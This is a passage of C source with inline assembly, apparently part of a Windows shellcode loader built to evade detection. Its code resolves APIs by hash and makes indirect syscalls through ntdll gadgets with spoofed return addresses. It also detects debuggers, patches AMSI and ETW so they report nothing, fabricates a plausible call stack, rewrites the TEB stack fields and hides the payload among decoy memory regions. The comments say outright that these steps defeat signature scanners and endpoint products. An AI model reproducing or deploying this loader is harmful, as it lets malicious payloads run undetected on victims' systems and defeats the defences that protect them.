        cur = cur->Flink;
    }
    return 0;
}

/* the base of our own image */
static ptr GetOwnImageBase(void) {
    MY_PEB* peb = (MY_PEB*)GetPEB();
    MY_PEB_LDR_DATA* ldr;
    PLIST_ENTRY head, cur;
    int guard = 0;
    if (!peb || !peb->Ldr) return 0;
    ldr = (MY_PEB_LDR_DATA*)peb->Ldr;
    head = &ldr->InMemoryOrder;
    cur = head->Flink;
    while (cur && cur != head && guard++ < 1024) {
        MY_LDR_ENTRY* e = (MY_LDR_ENTRY*)((u8*)cur - offsetof(MY_LDR_ENTRY, InMemoryOrder));
        if (e->DllBase == peb->ImageBaseAddress) return e->DllBase;
        cur = cur->Flink;
    }
    return peb->ImageBaseAddress;
}

static ptr ResolveFunction(ptr mod, DWORD fh) {
    MY_DOS_HEADER* dos;
    MY_NT_HEADERS* nt;
    DWORD dirStart, dirEnd;
    MY_EXPORT_DIRECTORY* ed;
    DWORD *fa, *fn;
    u16* fo;
    DWORD i;

    if (!mod) return 0;
    dos = (MY_DOS_HEADER*)mod;
    if (dos->e_magic != MY_DOS_SIGNATURE) return 0;
    nt = (MY_NT_HEADERS*)((u8*)mod + dos->e_lfanew);
    if (nt->Signature != MY_NT_SIGNATURE) return 0;
    dirStart = nt->OptionalHeader.DataDirectory[MY_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    dirEnd   = dirStart + nt->OptionalHeader.DataDirectory[MY_DIRECTORY_ENTRY_EXPORT].Size;
    if (!dirStart) return 0;
    ed = (MY_EXPORT_DIRECTORY*)((u8*)mod + dirStart);
    if (!ed->NumberOfNames || !ed->AddressOfNames) return 0;
    fa = (DWORD*)((u8*)mod + ed->AddressOfFunctions);
    fn = (DWORD*)((u8*)mod + ed->AddressOfNames);
    fo = (u16*)((u8*)mod + ed->AddressOfNameOrdinals);

    for (i = 0; i < ed->NumberOfNames; i++) {
        const char* name = (const char*)((u8*)mod + fn[i]);
        u32 rva;
        if (HashApi(name) != fh) continue;
        rva = fa[fo[i]];
        if (rva >= dirStart && rva < dirEnd) {
            /* forwarded export: "KERNEL32.Sleep" */
            const char* fwd = (const char*)((u8*)mod + rva);
            const char* dot = fwd;
            char leaf[64], fname[128];
            usize k = 0;
            while (*dot && *dot != '.') dot++;
            if (!*dot) return 0;
            while (fwd[k] && fwd[k] != '.' && k < 63) { leaf[k] = fwd[k]; k++; }
            leaf[k] = 0;
            k = 0;
            while (dot[1 + k] && k < 127) { fname[k] = dot[1 + k]; k++; }
            fname[k] = 0;
            {
                ptr h = GetModuleByHash(HashApi(leaf));
                if (h) return ResolveFunction(h, HashApi(fname));
            }
            return 0;
        }
        return (ptr)((u8*)mod + rva);
    }
    return 0;
}

/* ================================================================== */
/* 9. Assembly stubs                                                    */
/* ================================================================== */

/*
 * DoSyscall6(ssn, gadget, a1..a6)
 *
 *   rcx = ssn     rdx = gadget    r8 = a1    r9 = a2
 *   [rsp+0x28] = a3   [rsp+0x30] = a4   [rsp+0x38] = a5   [rsp+0x40] = a6
 *
 * The gadget is entered with `jmp`, so no return address of this module is
 * ever on the stack when the kernel unwinds the user stack at syscall entry.
 * The 8 bytes that `call` would have consumed are reserved explicitly and
 * filled with a `ret` address taken from ntdll, so the stack reads
 *
 *     [rsp]    = ntdll   (pushed by the syscall)
 *     [rsp+8]  = ntdll   (the ret gadget)
 *     [rsp+16] = the real caller
 *
 * and the syscall returns straight to the caller of DoSyscall6.
 *
 * The SSN is assembled byte by byte so that the stub does not contain the
 * canonical `mov eax, imm32` shape that signature scanners look for.
 *
 * g_NoSpoof selects the CET safe variant: a plain `call` (one CALL, one
 * RET, shadow stack balanced) instead of the jmp plus the extra ret.
 */
__asm__(
    ".text\n"
    ".globl DoSyscall6\n"
    ".globl CallShellcodeFakeStack\n"
    ".intel_syntax noprefix\n"
    "DoSyscall6:\n"
    "    cmp  qword ptr [rip + g_NoSpoof], 0\n"
    "    jne  .Lcallform\n"
    "    lea  r11, [rdx + 0]\n"                /* the gadget            */
    "    mov  r10, r8\n"                        /* syscall arg1          */
    "    mov  rax, r9\n"
    "    mov  rdx, rax\n"                       /* syscall arg2          */
    "    mov  r8,  qword ptr [rsp+0x28]\n"      /* syscall arg3          */
    "    mov  r9,  qword ptr [rsp+0x30]\n"      /* syscall arg4          */
    "    mov  rax, qword ptr [rsp+0x38]\n"
    "    mov  qword ptr [rsp+0x20], rax\n"      /* syscall arg5          */
    "    mov  rax, qword ptr [rsp+0x40]\n"
    "    mov  qword ptr [rsp+0x28], rax\n"      /* syscall arg6          */
    "    xor  eax, eax\n"
    "    mov  al, cl\n"
    "    mov  ah, ch\n"                         /* eax = the SSN         */
    "    mov  rcx, qword ptr [rip + g_RetGadget]\n"
    "    sub  rsp, 8\n"
    "    mov  qword ptr [rsp], rcx\n"
    "    jmp  r11\n"
    ".Lcallform:\n"
    "    mov  r11, rdx\n"
    "    mov  r10, r8\n"
    "    mov  rax, r9\n"
    "    mov  rdx, rax\n"
    "    mov  r8,  qword ptr [rsp+0x28]\n"
    "    mov  r9,  qword ptr [rsp+0x30]\n"
    "    mov  rax, qword ptr [rsp+0x38]\n"
    "    mov  qword ptr [rsp+0x20], rax\n"
    "    mov  rax, qword ptr [rsp+0x40]\n"
    "    mov  qword ptr [rsp+0x28], rax\n"
    "    xor  eax, eax\n"
    "    mov  al, cl\n"
    "    mov  ah, ch\n"
    "    call r11\n"
    "    ret\n"
    "CallShellcodeFakeStack:\n"
    "    push rbx\n"
    "    push rbp\n"
    "    push rdi\n"
    "    push rsi\n"
    "    push r12\n"
    "    push r13\n"
    "    push r14\n"
    "    push r15\n"
    "    mov  r11, rcx\n"                    /* the payload           */
    "    mov  qword ptr [rip + g_RealRsp], rsp\n"
    "    mov  rsp, rdx\n"                    /* switch to the fake    */
    "    lea  rbp, [rsp + 0x20]\n"           /* rbp points into it    */
    "    xor  ecx, ecx\n"                    /* the payload inherits  */
    "    xor  edx, edx\n"                    /* no loader state       */
    "    xor  r8d, r8d\n"
    "    xor  r9d, r9d\n"
    "    xor  r10d, r10d\n"
    "    lea  rax, [rip + .Lsc_ret]\n"
    "    mov  qword ptr [rsp - 16], rax\n"   /* a spare return address*/
    "    call r11\n"
    ".Lsc_ret:\n"
    "    mov  qword ptr [rip + g_ScReturn], rax\n"
    "    mov  rsp, qword ptr [rip + g_RealRsp]\n"
    "    pop  r15\n"
    "    pop  r14\n"
    "    pop  r13\n"
    "    pop  r12\n"
    "    pop  rsi\n"
    "    pop  rdi\n"
    "    pop  rbp\n"
    "    pop  rbx\n"
    "    ret\n"
    ".att_syntax\n"
);

NTSTATUS DoSyscall6(DWORD ssn, ptr gadget, ULONG64 a1, ULONG64 a2, ULONG64 a3,
                    ULONG64 a4, ULONG64 a5, ULONG64 a6);
void CallShellcodeFakeStack(ptr payload, ptr fakeStack);

/* ================================================================== */
/* 10. Syscall table                                                   */
/* ================================================================== */

static ptr FollowStub(ptr stub) {
    u8* p = (u8*)stub;
    int hop;
    for (hop = 0; hop < 4; hop++) {
        if (p[0] == 0xE9) { p = p + 5 + *(i32*)(p + 1); continue; }
        if (p[0] == 0xFF && p[1] == 0x25) {
            ptr* slot = (ptr*)(p + 6 + *(i32*)(p + 2));
            ptr target = *slot;
            if (!target) break;
            p = (u8*)target;
            continue;
        }
        break;
    }
    return (ptr)p;
}

/* parse a syscall stub and return its SSN and the address of `syscall; ret` */
static int ResolveStubEx(ptr func, DWORD* ssnOut, ptr* gadgetOut) {
    u8* p = (u8*)FollowStub(func);
    int i;
    DWORD ssn = 0;
    int haveSsn = 0;

    for (i = 0; i < 12; i++) {
        int len = DecodeInsnLen(p, 32);
        if (len <= 0) break;
        if (p[0] == 0xB8 && len >= 5) {
            ssn = (DWORD)((u32)p[1] | ((u32)p[2] << 8) | ((u32)p[3] << 16) | ((u32)p[4] << 24));
            haveSsn = 1;
        }
        if (p[0] == 0x0F && p[1] == 0x05) {
            if (p[2] == 0xC3 && haveSsn) {
                *ssnOut = ssn;
                *gadgetOut = (ptr)p;
                return 1;
            }
            break;
        }
        p += len;
    }
    {
        u8* q = (u8*)FollowStub(func);
        int k;
        for (k = 0; k + 2 < 48; k++) {
            if (q[k] == 0x0F && q[k+1] == 0x05 && q[k+2] == 0xC3) {
                int b;
                for (b = k - 1; b >= 0 && b > k - 8; b--) {
                    if (q[b] == 0xB8) {
                        *ssnOut = (DWORD)((u32)q[b+1] | ((u32)q[b+2] << 8) |
                                          ((u32)q[b+3] << 16) | ((u32)q[b+4] << 24));
                        *gadgetOut = (ptr)(q + k);
                        return 1;
                    }
                }
                break;
            }
        }
    }
    return 0;
}

/*
 * Collect the `syscall; ret` gadgets that already exist inside a module.
 *
 * The canonical Windows stub is
 *     4C 8B D1          mov r10, rcx
 *     B8 xx xx xx xx    mov eax, <ssn>
 *     0F 05             syscall
 *     C3                ret
 * so every syscall stub in ntdll contributes one `syscall; ret` address.
 * Using them means the loader never creates executable memory of its own and
 * the call graph is spread over hundreds of real ntdll addresses instead of
 * a handful of private ones.
 */
static DWORD CollectStubGadgets(ptr module, ptr* out, DWORD max) {
    MY_DOS_HEADER* dos;
    MY_NT_HEADERS* nt;
    MY_SECTION_HEADER* s;
    DWORD i, found = 0;

    if (!module || !out || !max) return 0;
    dos = (MY_DOS_HEADER*)module;
    if (dos->e_magic != MY_DOS_SIGNATURE) return 0;
    nt = (MY_NT_HEADERS*)((u8*)module + dos->e_lfanew);
    if (nt->Signature != MY_NT_SIGNATURE) return 0;
    s = (MY_SECTION_HEADER*)((u8*)nt + sizeof(u32) + sizeof(MY_FILE_HEADER) +
                             nt->FileHeader.SizeOfOptionalHeader);

    for (i = 0; i < nt->FileHeader.NumberOfSections && found < max; i++, s++) {
        u8 *start, *end, *p;
        if (!(s->Characteristics & MY_SCN_MEM_EXECUTE)) continue;
        if (!s->VirtualSize) continue;
        start = (u8*)module + s->VirtualAddress;
        end   = start + s->VirtualSize;
        p = start;
        while (p + 12 <= end) {
            /* 4C 8B D1 B8 xx xx xx xx 0F 05 C3 */
            if (p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1 && p[3] == 0xB8 &&
                p[8] == 0x0F && p[9] == 0x05 && p[10] == 0xC3) {
                out[found++] = (ptr)(p + 8);
                p += 12;
                continue;
            }
            p++;
        }
    }
    return found;
}

/* collect `ret` instructions that sit on a real instruction boundary */
static DWORD CollectRetGadgets(ptr module, ptr* out, DWORD max, int strict) {
    MY_DOS_HEADER* dos;
    MY_NT_HEADERS* nt;
    MY_SECTION_HEADER* s;
    DWORD i, found = 0;

    if (!module || !out || !max) return 0;
    dos = (MY_DOS_HEADER*)module;
    if (dos->e_magic != MY_DOS_SIGNATURE) return 0;
    nt = (MY_NT_HEADERS*)((u8*)module + dos->e_lfanew);
    if (nt->Signature != MY_NT_SIGNATURE) return 0;
    s = (MY_SECTION_HEADER*)((u8*)nt + sizeof(u32) + sizeof(MY_FILE_HEADER) +
                             nt->FileHeader.SizeOfOptionalHeader);

    for (i = 0; i < nt->FileHeader.NumberOfSections && found < max; i++, s++) {
        u8 *start, *end, *p;
        const u8* prev = 0;
        int prevLen = 0, run = 0;
        if (!(s->Characteristics & MY_SCN_MEM_EXECUTE)) continue;
        if (!s->VirtualSize) continue;
        start = (u8*)module + s->VirtualAddress;
        end   = start + s->VirtualSize;
        p = start;
        while (p < end) {
            int len = DecodeInsnLen(p, (usize)(end - p));
            int ok;
            if (len <= 0) { p++; run = 0; prev = 0; prevLen = 0; continue; }
            ok = (p[0] == 0xC3) && run >= (strict ? 3 : 1);
            if (ok && strict && !IsEpilogueByte(prev, prevLen)) ok = 0;
            if (ok) {
                out[found++] = (ptr)p;
                if (found >= max) return found;
                prev = 0; prevLen = 0; run = 0;
                p += len;
                continue;
            }
            prev = p; prevLen = len;
            p += len;
            run++;
        }
    }
    return found;
}

/* rotate over the ntdll gadget pool */
static ptr AcquireGadget(ptr realGadget) {
    if (!g_PoolCount) return realGadget;
    g_PoolSeq++;
    if ((g_PoolSeq % 3) == 0) return realGadget;      /* a third stays on the real stub */
    return g_Pool[(g_PoolSeq * 7) % g_PoolCount];
}

static ptr AcquireRetGadget(void) {
    if (!g_RetPoolCount) return g_RetGadget;
    g_RetGadget = g_RetPool[(g_RetSeq++) % g_RetPoolCount];
    return g_RetGadget;
}

static NTSTATUS DirectSyscall(DWORD ssn, ptr realGadget, ULONG64 a1, ULONG64 a2,
                              ULONG64 a3, ULONG64 a4, ULONG64 a5, ULONG64 a6) {
    AcquireRetGadget();
    return DoSyscall6(ssn, AcquireGadget(realGadget), a1, a2, a3, a4, a5, a6);
}

static NTSTATUS NtAllocate(ptr* base, usize* size, ULONG protect, ULONG type) {
    return DirectSyscall(g_SsnAllocate, g_GadgetAllocate, (ULONG64)(usize)-1,
                          (ULONG64)base, 0, (ULONG64)size, (ULONG64)type, (ULONG64)protect);
}

static NTSTATUS NtProtect(ptr* base, usize* size, ULONG newProt, ULONG* oldProt) {
    return DirectSyscall(g_SsnProtect, g_GadgetProtect, (ULONG64)(usize)-1,
                          (ULONG64)base, (ULONG64)size, (ULONG64)newProt, (ULONG64)oldProt, 0);
}

static NTSTATUS NtFree(ptr base) {
    usize sz = 0;
    return DirectSyscall(g_SsnFree, g_GadgetFree, (ULONG64)(usize)-1,
                          (ULONG64)&base, (ULONG64)&sz, (ULONG64)MEM_RELEASE, 0, 0);
}

static NTSTATUS NtDelay(BOOL alertable, i64* delay100ns) {
    return DirectSyscall(g_SsnDelay, g_GadgetDelay, (ULONG64)(u64)(alertable ? 1 : 0),
                          (ULONG64)delay100ns, 0, 0, 0, 0);
}

static NTSTATUS NtQueryProcess(DWORD cls, ptr info, ULONG len, ULONG* retLen) {
    return DirectSyscall(g_SsnQueryProcess, g_GadgetQueryProcess, (ULONG64)(usize)-1,
                          (ULONG64)cls, (ULONG64)info, (ULONG64)len, (ULONG64)retLen, 0);
}

static NTSTATUS NtSetThreadInfo(ptr handle, DWORD cls, ptr info, ULONG len) {
    return DirectSyscall(g_SsnSetThreadInfo, g_GadgetSetThreadInfo, (ULONG64)(usize)handle,
                          (ULONG64)cls, (ULONG64)info, (ULONG64)len, 0, 0);
}

static NTSTATUS NtGetContext(ptr handle, ptr ctx) {
    return DirectSyscall(g_SsnGetContext, g_GadgetGetContext, (ULONG64)(usize)handle,
                          (ULONG64)ctx, 0, 0, 0, 0);
}

static NTSTATUS NtWriteVm(ptr base, ptr buf, usize len, usize* written) {
    return DirectSyscall(g_SsnWriteVm, g_GadgetWriteVm, (ULONG64)(usize)-1,
                          (ULONG64)base, (ULONG64)buf, (ULONG64)len, (ULONG64)written, 0);
}

/* ================================================================== */
/* 11. Clocks                                                          */
/* ================================================================== */

static u64 GetTickCountQuad(void) { return *(volatile u64*)KUSD_TICK_COUNT_QUAD; }

static u64 GetTickMs(void) {
    u32 mult = *(volatile u32*)KUSD_TICK_MULTIPLIER;
    return (GetTickCountQuad() * (u64)mult) >> 24;
}

static u64 ReadTsc(void) {
    u32 lo, hi;
    __asm__ __volatile__("rdtsc" : "=a"(lo), "=d"(hi));
    return ((u64)hi << 32) | lo;
}

static void DelayMs(DWORD ms) {
    i64 li = -((i64)ms * 10000);
    NtDelay(MY_FALSE, &li);
}

/* ================================================================== */
/* 12. Anti-debug                                                      */
/* ================================================================== */

static int CheckPebFlags(void) {
    MY_PEB* peb = (MY_PEB*)GetPEB();
    if (!peb) return 1;
    if (peb->BeingDebugged) return 1;
    if (*(volatile u32*)((u8*)peb + 0xBC) & 0x70) return 1;
    return 0;
}

static int CheckDebugPort(void) {
    u64 port = 0;
    ULONG retLen = 0;
    if (!g_SsnQueryProcess) return 0;
    if (!NT_SUCCESS(NtQueryProcess(PROCESS_DEBUG_PORT, &port, sizeof(port), &retLen))) return 0;
    return port != 0;
}

static int CheckDebugObject(void) {
    u64 handle = 0;
    ULONG retLen = 0;
    if (!g_SsnQueryProcess) return 0;
    if (!NT_SUCCESS(NtQueryProcess(PROCESS_DEBUG_OBJECT_HANDLE, &handle, sizeof(handle), &retLen))) return 0;
    return handle != 0;
}

static int CheckDebugFlags(void) {
    ULONG flags = 0;
    ULONG retLen = 0;
    if (!g_SsnQueryProcess) return 0;
    if (!NT_SUCCESS(NtQueryProcess(PROCESS_DEBUG_FLAGS, &flags, sizeof(flags), &retLen))) return 0;
    return flags == 0;
}

static int CheckHardwareBreakpoints(void) {
    MY_CONTEXT ctx;
    if (!g_SsnGetContext) return 0;
    ZeroBuf((volatile u8*)&ctx, sizeof(ctx));
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    if (!NT_SUCCESS(NtGetContext((ptr)-1, &ctx))) return 0;
    if (ctx.Dr0 || ctx.Dr1 || ctx.Dr2 || ctx.Dr3) return 1;
    if (ctx.Dr7 & 0x0000000FULL) return 1;
    return 0;
}

static int CheckHeapFlags(void) {
    MY_PEB* peb = (MY_PEB*)GetPEB();
    u8* heap;
    if (!peb || !peb->ProcessHeap) return 0;
    heap = (u8*)peb->ProcessHeap;
    return ((*(volatile u32*)(heap + 0x10) & 0x70) ||
            (*(volatile u32*)(heap + 0x14) & 0x70)) ? 1 : 0;
}

/*
 * A fast timing oracle.  Two independent things have to hold:
 *
 *   - the wall clock has to have advanced by roughly the requested delay,
 *     which catches a debugger that short circuits NtDelayExecution;
 *   - the cycle count has to stay in proportion to the wall clock, which
 *     catches a debugger that single steps: the cycles explode while the
 *     clock does not.
 */
static int CheckTiming(void) {
    u64 t0, t1, ts0, ts1, elapsed, cycles;

    t0  = GetTickMs();
    ts0 = ReadTsc();
    DelayMs(TIMING_SLEEP_MS);
    ts1 = ReadTsc();
    t1  = GetTickMs();

    elapsed = t1 - t0;
    cycles  = ts1 - ts0;
    if (elapsed < TIMING_SLEEP_MS / 2) return 1;      /* the delay was skipped */
    if (elapsed > (u64)TIMING_SLEEP_MS * 10) return 1; /* the thread stalled   */
    if (cycles == 0) return 1;
    /* more than ~10 GHz worth of cycles per millisecond is not real time */
    if (cycles > elapsed * 10000000ull) return 1;
    return 0;
}

/* our own image must look untouched */
static int CheckImageIntegrity(void) {
    ptr base = GetOwnImageBase();
    MY_DOS_HEADER* dos;
    MY_NT_HEADERS* nt;
    if (!base) return 1;
    dos = (MY_DOS_HEADER*)base;
    if (dos->e_magic != MY_DOS_SIGNATURE) return 1;
    nt = (MY_NT_HEADERS*)((u8*)base + dos->e_lfanew);
    if (nt->Signature != MY_NT_SIGNATURE) return 1;
    if (nt->OptionalHeader.AddressOfEntryPoint >= nt->OptionalHeader.SizeOfImage) return 1;
    if (nt->OptionalHeader.NumberOfRvaAndSizes > 16) return 1;
    return 0;
}

static int IsSafeToExecute(void) {
    int bad = 0;
    if (g_SsnSetThreadInfo) NtSetThreadInfo((ptr)-1, THREAD_HIDE_FROM_DEBUGGER, 0, 0);
    if (CheckPebFlags())            bad = 1;
    if (CheckDebugPort())           bad = 1;
    if (CheckDebugObject())         bad = 1;
    if (CheckDebugFlags())          bad = 1;
    if (CheckHardwareBreakpoints()) bad = 1;
    if (CheckTiming())              bad = 1;
    if (CheckImageIntegrity())      bad = 1;
    (void)CheckHeapFlags();
    return !bad;
}

/* ================================================================== */
/* 13. AMSI / ETW - patched, then reverted                              */
/* ================================================================== */

#define MAX_PATCHES 8

typedef struct {
    ptr addr;
    u8  orig[8];
    u32 len;
} PATCH_REC;

static PATCH_REC g_Patches[MAX_PATCHES];
static DWORD g_PatchCount = 0;

static const u8 kPatchRet0[3] = { 0x31, 0xC0, 0xC3 };   /* xor eax,eax; ret */

static int ApplyPatch(ptr target, const u8* patch, u32 len) {
    const usize pageSize = 0x1000;
    ptr  page;
    usize delta, size;
    ULONG old = 0, restore = 0;
    usize written = 0;

    if (g_PatchCount >= MAX_PATCHES || len > 8) return 0;

    /*
     * Write first and only fall back to opening the page up.
     *
     * NtWriteVirtualMemory on our own process can write over a read-only
     * page, so the common case needs no NtProtect at all - which means
     * there is no window in which ntdll or amsi is writable and
     * executable, and the syscall sequence does not contain the
     * "protect a code page to RWX" step that endpoint products look for.
     */
    if (NT_SUCCESS(NtWriteVm(target, (ptr)patch, len, &written)) && written == len) {
        PATCH_REC* r = &g_Patches[g_PatchCount++];
        r->addr = target;
        r->len  = len;
        CopyBuf(r->orig, (const u8*)target, len);
        return 1;
    }

    page  = (ptr)((usize)target & ~(usize)(pageSize - 1));
    delta = (usize)((u8*)target - (u8*)page);
    size  = delta + len;
    if (!NT_SUCCESS(NtProtect(&page, &size, PAGE_EXECUTE_RW, &old))) return 0;
    if (!NT_SUCCESS(NtWriteVm(target, (ptr)patch, len, &written)) || written != len) {
        NtProtect(&page, &size, old, &restore);
        return 0;
    }
    NtProtect(&page, &size, old, &restore);

    /* remember the original bytes so the patch can be taken back out */
    {
        PATCH_REC* r = &g_Patches[g_PatchCount++];
        r->addr = target;
        r->len  = len;
        CopyBuf(r->orig, (const u8*)target, len);
    }
    return 1;
}

/* take the patches back out so nothing is left standing in memory */
static void RevertPatches(void) {
    DWORD i;
    for (i = 0; i < g_PatchCount; i++) {
        PATCH_REC* r = &g_Patches[i];
        usize written = 0;
        if (NT_SUCCESS(NtWriteVm(r->addr, (ptr)r->orig, r->len, &written)))
            continue;                       /* the page was never opened up */
        {
            const usize pageSize = 0x1000;
            ptr  page = (ptr)((usize)r->addr & ~(usize)(pageSize - 1));
            usize delta = (usize)((u8*)r->addr - (u8*)page);
            usize size = delta + r->len;
            ULONG old = 0, restore = 0;
            if (!NT_SUCCESS(NtProtect(&page, &size, PAGE_EXECUTE_RW, &old))) continue;
            if (NT_SUCCESS(NtWriteVm(r->addr, (ptr)r->orig, r->len, &written)))
                NtProtect(&page, &size, old, &restore);
        }
    }
    g_PatchCount = 0;
}

static int PatchAmsi(void) {
#if ENABLE_AMSI_PATCH
    ptr amsi = GetModuleByHash(HashName(NAME_AMSI));
    ptr fn;
    if (!amsi) {
        ptr loadLib = g_hKernel32 ? ResolveFunction(g_hKernel32, HashName(NAME_LOADLIB)) : 0;
        if (!loadLib) return 0;
        {
            typedef ptr (*fn_lll)(const u16*, ptr, DWORD);
            u16 path[64];
            const char* src = NameText(NAME_AMSI);
            int i;
            for (i = 0; src[i] && i < 63; i++) path[i] = (u16)src[i];
            path[i] = 0;
            amsi = ((fn_lll)loadLib)(path, 0, 0x00000800u);
        }
        if (!amsi) return 0;
    }
    fn = ResolveFunction(amsi, HashName(NAME_AMSISCAN));
    if (!fn) return 0;
    if (!ApplyPatch(fn, kPatchRet0, sizeof(kPatchRet0))) return 0;
    TRACE("amsi neutralised");
    return 1;
#else
    return 0;
#endif
}

static int PatchEtw(void) {
#if ENABLE_ETW_PATCH
    static const int ids[3] = { NAME_ETWWRITE, NAME_ETWFULL, NAME_ETWXFER };
    int i, n = 0;
    for (i = 0; i < 3; i++) {
        ptr fn = ResolveFunction(g_hNtdll, HashName(ids[i]));
        if (!fn) continue;
        if (ApplyPatch(fn, kPatchRet0, sizeof(kPatchRet0))) n++;
    }
    TRACE("etw neutralised (%d)", n);
    return n;
#else
    return 0;
#endif
}

/* ================================================================== */
/* 14. The fabricated stack                                             */
/* ================================================================== */

typedef struct {
    ptr   region;
    usize size;
    ptr   rsp;          /* the value handed to the trampoline */
    u64   stackBase;    /* what the TEB should claim        */
    u64   stackLimit;
    int   inImage;      /* the region belongs to the image   */
} FAKE_STACK;

static ptr PickExport(ptr module, u32 index) {
    MY_DOS_HEADER* dos;
    MY_NT_HEADERS* nt;
    DWORD expRva;
    MY_EXPORT_DIRECTORY* ed;
    DWORD* fa;
    DWORD i, count;
    if (!module) return 0;
    dos = (MY_DOS_HEADER*)module;
    if (dos->e_magic != MY_DOS_SIGNATURE) return 0;
    nt = (MY_NT_HEADERS*)((u8*)module + dos->e_lfanew);
    if (nt->Signature != MY_NT_SIGNATURE) return 0;
    expRva = nt->OptionalHeader.DataDirectory[MY_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    if (!expRva) return 0;
    ed = (MY_EXPORT_DIRECTORY*)((u8*)module + expRva);
    if (!ed->NumberOfFunctions) return 0;
    fa = (DWORD*)((u8*)module + ed->AddressOfFunctions);
    count = ed->NumberOfFunctions;
    for (i = 0; i < count; i++) {
        u32 rva = fa[i];
        if (!rva) continue;
        if (index == 0) return (ptr)((u8*)module + rva);
        index--;
    }
    return 0;
}

static ptr PickPlausibleCodeAddr(void) {
    ptr bases[2];
    int n = 0, i;
    bases[n++] = g_hKernel32;
    bases[n++] = g_hNtdll;
    for (i = 0; i < n; i++) {
        if (!bases[i]) continue;
        {
            ptr e = PickExport(bases[i], RngRange(512));
            if (e) return e;
        }
    }
    return g_hNtdll ? g_hNtdll : (g_hKernel32 ? g_hKernel32 : 0);
}

static ptr FindCallReturn(ptr func, DWORD maxBytes) {
    u8* p = (u8*)FollowStub(func);
    u8* limit = p + maxBytes;
    ptr last = 0;
    while (p < limit) {
        int len = DecodeInsnLen(p, (usize)(limit - p));
        if (len <= 0) { p++; continue; }
        if (p[0] == 0xE8) last = (ptr)(p + 5);
        else if (p[0] == 0xFF && len >= 2) {
            int reg = (p[1] >> 3) & 7;
            if (reg == 2 || reg == 3 || reg == 4 || reg == 5) last = (ptr)(p + len);
        }
        if (p[0] == 0xC3 || p[0] == 0xC2) {
            if (last) return last;
            return (ptr)(p + len);
        }
        p += len;
    }
    return last;
}

/*
 * Build the fabricated stack.
 *
 * The region is the size of the thread's real stack (taken from the TEB) so
 * that it does not stand out by its size, and the frame chain is built at
 * its top: 18 frames, each with the 32 bytes of shadow space the Windows
 * x64 ABI mandates, a plausible saved RBP chain and 16 byte alignment.
 */
static int BuildFakeStack(FAKE_STACK* fs) {
    ptr region = 0;
    usize size;
    u8 *chainTop, *frameBase;
    ptr rtlUserThreadStart = 0, baseThreadInitThunk = 0;
    ptr raKernel32 = 0, raNtdll = 0;
    ptr teb = GetTEB();
    u64 realBase = 0, realLimit = 0;
    int i;

    ZeroBuf((volatile u8*)fs, sizeof(*fs));

    if (teb) {
        realBase  = *(u64*)((u8*)teb + TEB_STACK_BASE);
        realLimit = *(u64*)((u8*)teb + TEB_STACK_LIMIT);
    }
    size = (realBase > realLimit) ? (usize)(realBase - realLimit) : FAKE_STACK_FALLBACK;
    if (size < 0x10000) size = FAKE_STACK_FALLBACK;
    size = (size + 0xFFF) & ~(usize)0xFFF;

    /*
     * The stack is a private, writable allocation - it is not executable,
     * so private memory for it is unremarkable, and keeping it out of the
     * image avoids a multi megabyte .bss in the file (a virtual-to-file
     * ratio that file level heuristics do look at).
     */
    if (!NT_SUCCESS(NtAllocate(&region, &size, PAGE_READWRITE, MEM_COMMIT | MEM_RESERVE)))
        return 0;

    if (g_hNtdll)    rtlUserThreadStart  = ResolveFunction(g_hNtdll, HashName(NAME_RTLUSTART));
    if (g_hKernel32) baseThreadInitThunk = ResolveFunction(g_hKernel32, HashName(NAME_BASETHREAD));
    if (baseThreadInitThunk) raKernel32 = FindCallReturn(baseThreadInitThunk, 0x80);
    if (rtlUserThreadStart)  raNtdll     = FindCallReturn(rtlUserThreadStart, 0x100);

    chainTop = (u8*)region + size;
    chainTop = (u8*)(((usize)chainTop) & ~(usize)0xF);
    frameBase = chainTop - (usize)FAKE_STACK_FRAMES * FRAME_STRIDE;
    if ((usize)frameBase < (usize)region + 0x1000) { NtFree(region); return 0; }

    for (i = 0; i < FAKE_STACK_FRAMES; i++) {
        u8* f = frameBase + (usize)i * FRAME_STRIDE;
        u64* q = (u64*)f;
        ptr ra;
        int j;
        if (i == 1 && raKernel32) ra = raKernel32;
        else if (i == 2 && raNtdll) ra = raNtdll;
        else {
            /* Use an address inside the function body (after a call site),
             * not the entry point: legitimate return addresses never point
             * at function prologues. */
            ptr fn  = PickPlausibleCodeAddr();
            ptr mid = fn ? FindCallReturn(fn, 0xC0) : 0;
            ra = mid ? mid : fn;
        }
        q[0] = (u64)ra;
        q[1] = (i + 1 < FAKE_STACK_FRAMES)
             ? (u64)(frameBase + (usize)(i + 1) * FRAME_STRIDE)
             : (u64)frameBase;
        for (j = 2; j < FRAME_STRIDE / 8; j++) {
            u64 v;
            switch (j & 3) {
            case 0:  v = (u64)PickPlausibleCodeAddr(); break;
            case 1:  v = GetTickCountQuad(); break;
            case 2:  v = (u64)(region + size); break;
            default: v = RngNext(); break;
            }
            q[j] = v;
        }
    }

    fs->region     = region;
    fs->size       = size;
    fs->inImage    = 0;
    fs->rsp        = (ptr)(frameBase + 8);
    fs->stackLimit = (u64)region;
    fs->stackBase  = (u64)(region + size);
    return 1;
}

/* make the thread's TEB describe the fabricated stack */
static void ApplyTebStack(FAKE_STACK* fs, u64* savedBase, u64* savedLimit) {
    ptr teb = GetTEB();
    if (!teb) return;
    *savedBase  = *(u64*)((u8*)teb + TEB_STACK_BASE);
    *savedLimit = *(u64*)((u8*)teb + TEB_STACK_LIMIT);
    *(u64*)((u8*)teb + TEB_STACK_BASE)  = fs->stackBase;
    *(u64*)((u8*)teb + TEB_STACK_LIMIT) = fs->stackLimit;
}

static void RestoreTebStack(u64 savedBase, u64 savedLimit) {
    ptr teb = GetTEB();
    if (!teb) return;
    *(u64*)((u8*)teb + TEB_STACK_BASE)  = savedBase;
    *(u64*)((u8*)teb + TEB_STACK_LIMIT) = savedLimit;
}

/* ================================================================== */
/* 15. Decoys                                                          */
/* ================================================================== */

typedef struct {
    ptr   base;
    usize size;
    ULONG protect;
    int   used;
} DECOY;

/*
 * The decoys vary in size, allocation type and protection, carry
 * structured content instead of noise, and stay alive across the
 * execution.  The payload itself lives in one of them, so the buffer that
 * is executed has the same allocation history as the others.
 */
static void CreateDecoys(DECOY* decoys, usize realSize, const u8* blob, usize blobLen) {
    int i;
